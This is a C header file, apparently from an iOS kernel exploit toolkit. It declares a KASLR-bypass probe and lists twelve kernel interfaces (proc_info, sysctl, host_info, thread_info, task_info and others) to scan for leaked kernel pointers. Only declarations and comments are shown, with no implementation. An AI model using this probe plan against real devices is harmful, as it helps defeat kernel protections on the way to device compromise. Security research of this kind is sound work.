#ifndef PROCINFO_LEAK_H
#define PROCINFO_LEAK_H

#include <stdint.h>
#include <stdbool.h>

// KASLR defeat via proc_info / sysctl / host_info / processor_set
//
// Multiple kernel interfaces return structured data that may
// contain un-sanitized kernel pointers on iOS 27.0.1:
//
//   1. proc_info(PROC_PIDLISTFDS) — file descriptors may leak fg_data
//   2. proc_info(PROC_PIDTASKINFO) — task struct fields
//   3. proc_info(PROC_PIDTASKALLINFO) — combined proc+task info
//   4. proc_info(PROC_PIDTHREADINFO) — thread kernel addresses
//   5. sysctl(kern.proc.pid.N) — kinfo_proc with p_addr, etc.
//   6. sysctl(kern.proc.all) — full process table scan
//   7. host_info(HOST_VM_INFO64) — vm stats, zone info
//   8. host_info(HOST_PROCESSOR_INFO) — per-CPU data pointers
//   9. processor_set_info — pset kernel address
//  10. thread_info(THREAD_IDENTIFIER_INFO) — thread_handle (kptr)
//  11. task_info(TASK_VM_INFO) — page table base, etc.
//  12. mach_port_request_notification — reply port may leak
//
// Every returned buffer is scanned byte-by-byte (8-byte aligned)
// for values matching the kernel VA range.

#define PI_LEAK_LOG_SIZE  8192

typedef struct {
    bool     kaslr_defeated;
    uint64_t kernel_slide;
    uint64_t kernel_base;
    uint64_t leaked_ptr;
    char     source[64];

    int  probes_tried;
    int  probes_with_data;

    int  logbuf_len;
    char logbuf[PI_LEAK_LOG_SIZE];
} procinfo_leak_result_t;

// Run all proc_info/sysctl/host_info KASLR probes.
// Returns kernel slide, or 0 on failure.
uint64_t kaslr_probe_procinfo(procinfo_leak_result_t *result);

#endif
